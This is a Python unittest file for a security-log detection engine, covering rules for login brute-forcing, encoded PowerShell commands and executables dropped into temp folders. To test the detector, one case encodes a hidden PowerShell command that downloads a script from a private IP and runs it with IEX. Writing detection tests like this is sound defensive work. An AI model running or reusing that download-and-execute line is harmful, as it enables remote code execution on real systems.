"""Pass 4 — DetectionEngine rule tests (plan §7.6, US-TST-02 / US-REL-01). Pure Python, no Qt."""
from __future__ import annotations

import base64
import copy
import random
import unittest

from src.core.config_loader import DEFAULT_THRESHOLDS
from src.core.models import LogEvent
from src.core.seed import (
    make_linux_ssh_accept, make_linux_ssh_fail, make_win_file_create, make_win_logon_failure,
    make_win_logon_success, make_win_process, make_win_service,
)
from src.engines.detection_engine import (
    BruteForceRule, DetectionEngine, EncodedPowerShellRule, SuspiciousTempDropRule,
)

T0 = 1_800_000_000.0
W11 = "Windows 11"


def thresholds(**overrides) -> dict:
    th = copy.deepcopy(DEFAULT_THRESHOLDS)
    for path, value in overrides.items():
        section, key = path.split("__")
        th[section][key] = value
    return th


def fails(n: int, start: float = T0, step: float = 5.0, host: str = "LAB-PC-04", user: str = "Administrator",
          ip: str = "192.168.1.45") -> list[LogEvent]:
    return [make_win_logon_failure(start + i * step, host, W11, user, ip) for i in range(n)]


def enc(script: str) -> str:
    return base64.b64encode(script.encode("utf-16-le")).decode()


class BruteForceTests(unittest.TestCase):
    def setUp(self) -> None:
        self.engine = DetectionEngine(thresholds())

    def test_five_within_window_raises_exactly_one_high_alert(self) -> None:
        events = fails(5)
        out = self.engine.evaluate(events)
        self.assertEqual(len(out.alerts), 1)
        a = out.alerts[0].alert
        self.assertEqual((a.severity, a.category, a.rule_id, a.rule_ref), ("HIGH", "Brute-Force Login",
                                                                           "BRUTE_FORCE_01", "FR-05"))
        self.assertEqual(a.title, "Password Brute-Force Attempt Detected")
        self.assertIn("5 failed login attempts (Event ID 4625) for user 'Administrator' within 20 seconds", a.summary)
        self.assertIn("configured threshold: 5 attempts in 60s", a.summary)
        self.assertEqual(len(out.alerts[0].events), 5)          # every event in the window is evidence
        self.assertEqual(events[-1].rule_match, "Brute-Force (>5/1m)")
        self.assertTrue(events[-1].summary.endswith("(5 attempts in 60s)"))

    def test_four_attempts_no_alert(self) -> None:
        self.assertEqual(len(self.engine.evaluate(fails(4)).alerts), 0)

    def test_five_spread_over_61_seconds_no_alert(self) -> None:
        self.assertEqual(len(self.engine.evaluate(fails(5, step=15.25)).alerts), 0)   # 61 s span

    def test_seven_escalates_to_critical_single_alert_same_batch(self) -> None:
        out = self.engine.evaluate(fails(7))
        self.assertEqual(len(out.alerts), 1)
        self.assertEqual(out.alerts[0].alert.severity, "CRITICAL")
        self.assertEqual(len(out.alerts[0].events), 7)
        self.assertEqual(out.escalations, [])

    def test_seven_across_batches_escalates_existing_alert(self) -> None:
        events = fails(7)
        out1 = self.engine.evaluate(events[:5])
        out1.alerts[0].alert_id = 1042                        # committed by the coordinator
        out2 = self.engine.evaluate(events[5:])
        self.assertEqual(out2.alerts, [])
        self.assertEqual(len(out2.escalations), 1)
        esc = out2.escalations[0]
        self.assertIs(esc.target, out1.alerts[0])
        self.assertEqual(esc.severity, "CRITICAL")
        self.assertIn("7 failed login attempts", esc.summary)
        self.assertEqual(sum(len(link.events) for link in out2.links), 2)   # new failures linked as evidence
        self.assertEqual(events[-1].severity, "CRITICAL")

    def test_cooldown_then_new_alert(self) -> None:
        out = self.engine.evaluate(fails(5) + fails(5, start=T0 + 400))   # cooldown 300 s
        self.assertEqual(len(out.alerts), 2)

    def test_keys_are_independent(self) -> None:
        events = fails(3, ip="10.0.0.1") + fails(3, ip="10.0.0.2") + fails(3, user="m.chen")
        self.assertEqual(len(self.engine.evaluate(events).alerts), 0)

    def test_linux_patterns(self) -> None:
        lines = [make_linux_ssh_fail(T0 + i, "ubuntu-node-01", "Ubuntu 22.04", "deploy", "10.0.4.22", invalid=True)
                 for i in range(5)]
        out = self.engine.evaluate(lines)
        self.assertEqual(len(out.alerts), 1)
        self.assertEqual(out.alerts[0].alert.source, "Linux")
        self.assertEqual(len(self.engine.evaluate(
            [make_linux_ssh_accept(T0 + 100 + i, "ubuntu-node-01", "Ubuntu 22.04", "u", "1.1.1.1")
             for i in range(9)]).alerts), 0)

    def test_success_and_other_ids_ignored(self) -> None:
        events = [make_win_logon_success(T0 + i, "LAB-PC-01", W11, "a", "1.2.3.4") for i in range(10)]
        self.assertEqual(len(self.engine.evaluate(events).alerts), 0)

    def test_order_independent_within_batch(self) -> None:
        events = fails(6)
        random.Random(3).shuffle(events)
        self.assertEqual(len(self.engine.evaluate(events).alerts), 1)

    def test_burst_10000_mixed_events_three_attack_keys(self) -> None:
        """US-REL-01: no sampling — exactly 3 alerts in a 10k mixed burst (100 % accuracy, 0 misses)."""
        rng = random.Random(7)
        events: list[LogEvent] = []
        for i in range(9_979):
            ts = T0 + i * 0.05
            r = rng.random()
            if r < 0.4:
                events.append(make_win_logon_success(ts, "LAB-PC-0%d" % rng.randint(1, 5), W11, "u%d" % (i % 9),
                                                     f"10.9.{i % 200}.{i % 250}"))
            elif r < 0.55:  # isolated failures: never 5 for the same key within 60 s
                events.append(make_win_logon_failure(ts, "LAB-PC-02", W11, f"user{i}", f"172.16.{i % 250}.1"))
            elif r < 0.8:
                events.append(make_win_service(ts, "LAB-PC-03", W11, "BITS", "running"))
            else:
                events.append(make_win_process(ts, "LAB-PC-01", W11, "m.chen", "C:\\Windows\\explorer.exe"))
        attacks = (fails(7, start=T0 + 50, step=3, ip="203.0.113.5") + fails(6, start=T0 + 200, step=4,
                   host="LAB-PC-05", user="svc") + fails(8, start=T0 + 300, step=2, user="root", ip="198.51.100.9"))
        events += attacks
        rng.shuffle(events)
        # The isolated failures reuse each 172.16.x.1 source for many usernames, which *is* password
        # spraying; this test is about brute-force accuracy, so spraying is off here (see SprayingTests).
        out = DetectionEngine(thresholds(password_spraying__enabled=False)).evaluate(events)
        self.assertEqual(len(out.alerts), 3)
        self.assertEqual(sorted(len(p.events) for p in out.alerts), [6, 7, 8])
        self.assertEqual(sorted(p.alert.severity for p in out.alerts), ["CRITICAL", "CRITICAL", "HIGH"])

    def test_hot_reload_keeps_state_and_uses_new_threshold(self) -> None:
        events = fails(4)
        self.assertEqual(self.engine.evaluate(events[:3]).alerts, [])
        self.engine.update_thresholds(thresholds(brute_force__failed_logins=4))
        out = self.engine.evaluate(events[3:])               # 4th failure now crosses the new threshold
        self.assertEqual(len(out.alerts), 1)
        self.assertEqual(events[-1].rule_match, "Brute-Force (>4/1m)")

    def test_prime_warms_window_without_alerting(self) -> None:
        old = fails(4)
        self.engine.prime(old)
        out = self.engine.evaluate(fails(1, start=T0 + 25))
        self.assertEqual(len(out.alerts), 1)


class EncodedCommandTests(unittest.TestCase):
    def setUp(self) -> None:
        self.engine = DetectionEngine(thresholds())

    def proc(self, cmd: str, ts: float = T0) -> LogEvent:
        return make_win_process(ts, "LAB-PC-02", W11, "svc_automation", cmd)

    def test_benign_encoded_is_high_with_decoded_text(self) -> None:
        out = self.engine.evaluate([self.proc(f"powershell.exe -enc {enc('Write-Host hi')}")])
        self.assertEqual(len(out.alerts), 1)
        a = out.alerts[0].alert
        self.assertEqual((a.severity, a.category, a.rule_id), ("HIGH", "Encoded Command", "ENCODED_PS_01"))
        self.assertIn('"decoded_command": "Write-Host hi"', a.evidence_json)
        self.assertNotIn("FR-0", a.summary)

    def test_critical_keyword_and_variants(self) -> None:
        payload = enc("IEX (New-Object Net.WebClient).DownloadString('http://10.0.0.5/a')")
        for flag in ("-e", "-ec", "-EncodedCommand", "/enc"):
            with self.subTest(flag=flag):
                eng = DetectionEngine(thresholds())
                out = eng.evaluate([self.proc(f"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe "
                                              f"-nop -w hidden {flag} {payload}")])
                self.assertEqual(out.alerts[0].alert.severity, "CRITICAL")
        pwsh = DetectionEngine(thresholds()).evaluate([self.proc(f"pwsh -enc {enc('IEX $x')}")])
        self.assertEqual(pwsh.alerts[0].alert.severity, "CRITICAL")

    def test_dedup_and_non_matches(self) -> None:
        cmd = f"powershell -enc {enc('Get-Date')}"
        out = self.engine.evaluate([self.proc(cmd), self.proc(cmd, T0 + 5)])
        self.assertEqual(len(out.alerts), 1)
        none = self.engine.evaluate([self.proc("powershell -File C:\\Scripts\\inventory.ps1"),
                                     self.proc("powershell -enc short"),
                                     self.proc("notepad.exe -enc " + enc("Write-Host x"))])
        self.assertEqual(none.alerts, [])

    def test_scriptblock_raw_field(self) -> None:
        ev = LogEvent(ts=T0, severity="INFO", os_source="Windows", category="Process Execution",
                      summary="ScriptBlock executed: …", event_id="4104",
                      raw='{"ScriptBlockText": "powershell -e ' + enc("Invoke-Expression $p") + '"}', host="H")
        self.assertEqual(self.engine.evaluate([ev]).alerts[0].alert.severity, "CRITICAL")

    def test_disabled(self) -> None:
        eng = DetectionEngine(thresholds(encoded_command__enabled=False))
        self.assertEqual(eng.evaluate([self.proc(f"powershell -enc {enc('IEX x')}")]).alerts, [])


class TempDropTests(unittest.TestCase):
    def setUp(self) -> None:
        self.engine = DetectionEngine(thresholds())

    def drop(self, path: str, ts: float = T0) -> LogEvent:
        return make_win_file_create(ts, "LAB-PC-04", W11, "m.chen", path, "chrome.exe", 2.4)

    def test_risky_drop_medium_with_scan_request(self) -> None:
        ev = self.drop("C:\\Temp\\setup_patch_x64.exe")
        out = self.engine.evaluate([ev])
        self.assertEqual(len(out.alerts), 1)
        a = out.alerts[0].alert
        self.assertEqual((a.severity, a.category, a.rule_id, a.rule_ref), ("MEDIUM", "Temp Executable",
                                                                           "TEMP_EXEC_01", "FR-07"))
        self.assertEqual(a.summary, "C:\\Temp\\setup_patch_x64.exe created")
        self.assertEqual(out.scan_requests[0][1], "C:\\Temp\\setup_patch_x64.exe")
        self.assertEqual(ev.rule_match, "Temp Folder Executable")

    def test_ignored_cases(self) -> None:
        out = self.engine.evaluate([self.drop("C:\\Temp\\notes.txt"), self.drop("C:\\Program Files\\App\\app.exe"),
                                    self.drop("C:\\Users\\a\\Downloads\\x.ps1", T0 + 1)])
        self.assertEqual([p.alert.file_path for p in out.alerts], ["C:\\Users\\a\\Downloads\\x.ps1"])

    def test_powershell_policy_probe_is_excluded(self) -> None:
        # Seen 33x in the benign replay of the live database: PowerShell's execution-policy probe.
        probe = self.drop("C:\\Users\\a\\AppData\\Local\\Temp\\__PSScriptPolicyTest_ntrmn50p.5o4.ps1")
        self.assertEqual(self.engine.evaluate([probe]).alerts, [])
        self.assertEqual(len(self.engine.evaluate([self.drop("C:\\Users\\a\\Downloads\\start.bat")]).alerts), 1)

    def test_dedup_within_cooldown_and_auto_scan_flag(self) -> None:
        out = self.engine.evaluate([self.drop("C:\\Temp\\a.exe"), self.drop("C:\\Temp\\a.exe", T0 + 10)])
        self.assertEqual(len(out.alerts), 1)
        eng = DetectionEngine(thresholds(temp_drops__auto_scan=False))
        self.assertEqual(eng.evaluate([self.drop("C:\\Temp\\b.exe")]).scan_requests, [])


class EngineTests(unittest.TestCase):
    def test_active_rules_and_rule_failure_isolated(self) -> None:
        eng = DetectionEngine(thresholds())
        ids = [r["rule_id"] for r in eng.active_rules()]
        self.assertEqual(ids[:3], [BruteForceRule.rule_id, EncodedPowerShellRule.rule_id,
                                   SuspiciousTempDropRule.rule_id])
        self.assertIn("PASSWORD_SPRAY_01", ids)
        self.assertTrue(any(i.startswith("SIGMA_") for i in ids))

        class Boom(BruteForceRule):
            def evaluate(self, ev, out):  # noqa: ANN001
                raise RuntimeError("bug")
        eng.rules.insert(0, Boom(thresholds()))
        with self.assertLogs("src.engines.detection_engine", "ERROR"):
            out = eng.evaluate(fails(5))
        self.assertEqual(len(out.alerts), 1)   # the other rules still ran


if __name__ == "__main__":
    unittest.main()
